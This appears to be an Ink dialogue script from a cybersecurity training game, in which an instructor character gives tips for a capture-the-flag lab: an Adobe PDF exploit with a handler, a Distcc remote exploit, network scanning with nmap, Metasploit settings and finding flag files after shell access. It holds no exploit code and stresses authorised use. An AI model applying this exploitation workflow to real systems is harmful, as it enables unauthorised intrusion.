    Penetration Testing Instructor: First, check that Windows firewall isn't blocking the connection. Usually it won't block outbound connections, but double-check.

    Penetration Testing Instructor: Verify your IP addresses are correct - use the host-only network addresses that start with the same three octets.

    Penetration Testing Instructor: Make sure your handler is actually running when the victim opens the PDF.

    Penetration Testing Instructor: Check that you're opening with Adobe Reader, not another PDF viewer.

    { asked_34 == 1:
        ~ instructor_rapport += 5
    }

+ (asked_35) [Tips for the Distcc exploit?]
    Penetration Testing Instructor: The Linux victim VM is the server running Distcc. You can't open it directly - that's expected.

    Penetration Testing Instructor: Find its address by scanning from Kali: "nmap -sn NET.1-254", where NET is the first three numbers of your Kali address.

    Penetration Testing Instructor: The server is on that network, and it's neither Kali nor the Windows VM.

    Penetration Testing Instructor: After you get shell access, remember you can upgrade to an interactive shell with that Python one-liner.

    Penetration Testing Instructor: Look in the distccd user's home directory for the flag file.

    { asked_35 == 1:
        ~ instructor_rapport += 5
    }

+ (asked_36) [General troubleshooting advice?]
    Penetration Testing Instructor: Always double-check your IP addresses. Getting the wrong IP is the most common mistake.

    Penetration Testing Instructor: Pay attention to whether you need LHOST (local host - your Kali IP) or RHOST (remote host - victim IP).

    Penetration Testing Instructor: If something doesn't work, run "show options" again to verify all settings before running the exploit.

    Penetration Testing Instructor: Use ifconfig to check your Kali IP and ipconfig to check Windows IP.

    { asked_36 == 1:
        ~ instructor_rapport += 5
    }

+ (asked_37) [What should I do once I have shell access?]
    Penetration Testing Instructor: First, verify you have access by running basic commands like "whoami" and "dir" or "ls".

    Penetration Testing Instructor: Navigate to the user's home directory and look for flag files.

    Penetration Testing Instructor: For Distcc, look in /home for user directories, then search for flag files.

    Penetration Testing Instructor: List what's in each folder first, then read the file that stands out.

    { asked_37 == 1:
        ~ instructor_rapport += 5
    }

+ [Back to main menu]
    -> vulnerability_hub
- -> challenge_tips_menu

=== ready_for_practice ===
Penetration Testing Instructor: Excellent! You're ready to start the practical exercises.

{ ready_for_practice == 1:
    ~ instructor_rapport += 10
    ~ exploitation_ethics += 10
}

Penetration Testing Instructor: Remember: the knowledge you've gained about vulnerabilities and exploitation is powerful. Use it only for authorised security testing, penetration testing engagements, and defensive purposes.

Penetration Testing Instructor: Understanding how attacks work makes you a better defender. But wielding these tools without authorisation is both illegal and unethical.

Penetration Testing Instructor: In the lab environment, you'll practice both local exploits (the Adobe PDF vulnerability) and remote exploits (the Distcc vulnerability).

-> ready_for_practice_menu

=== ready_for_practice_menu ===
+ (asked_38) [Any final advice before I start?]
    Penetration Testing Instructor: Take your time and read the error messages carefully. Metasploit is verbose and will tell you what went wrong.

    Penetration Testing Instructor: Use tab completion and command history to work more efficiently.

    Penetration Testing Instructor: Document what you're doing as you go - it helps with troubleshooting and writing reports later.

    Penetration Testing Instructor: Most importantly: if you get stuck, check "show options" to verify your settings, and make sure your IP addresses are correct.

    Penetration Testing Instructor: Good luck, Agent. This is where theory meets practice.

    { asked_38 == 1:
        ~ instructor_rapport += 10
    }

+ [Back to main menu]
    -> vulnerability_hub
- -> ready_for_practice_menu

-> vulnerability_hub

// Event-triggered: the lab's one flag has been handed in.
=== flags_completed_congrats ===
~ instructor_rapport += 10
#influence_increased

Penetration Testing Instructor: That's the flag, and it's the only one in this lab. Nicely done.

Penetration Testing Instructor: You got into a server through a flaw in one of its network services, then found your way around it.

-> vulnerability_hub
